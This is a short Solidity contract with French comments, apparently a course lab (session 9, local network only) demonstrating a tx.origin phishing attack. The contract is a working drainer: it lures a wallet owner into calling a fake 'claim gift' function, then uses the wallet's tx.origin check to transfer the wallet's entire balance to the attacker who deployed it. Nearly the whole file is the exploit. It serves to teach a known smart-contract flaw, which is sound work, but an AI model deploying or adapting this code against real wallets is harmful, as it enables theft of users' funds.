// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IWallet {
    function envoyer(address payable vers, uint256 montant) external;
}

/// @notice LABORATOIRE : le contrat piege du cours (seance 9). Reseau local uniquement.
contract PiegeTxOrigin {
    IWallet public immutable cible; // le portefeuille a vider
    address payable public immutable pirate; // celui qui recoit l'argent

    constructor(address wallet) {
        cible = IWallet(wallet);
        pirate = payable(msg.sender);
    }

    // Le proprietaire croit recevoir un cadeau et clique ici.
    // Dans le portefeuille : tx.origin = proprietaire, msg.sender = ce contrat.
    function reclamerCadeau() external {
        cible.envoyer(pirate, address(cible).balance);
    }
}
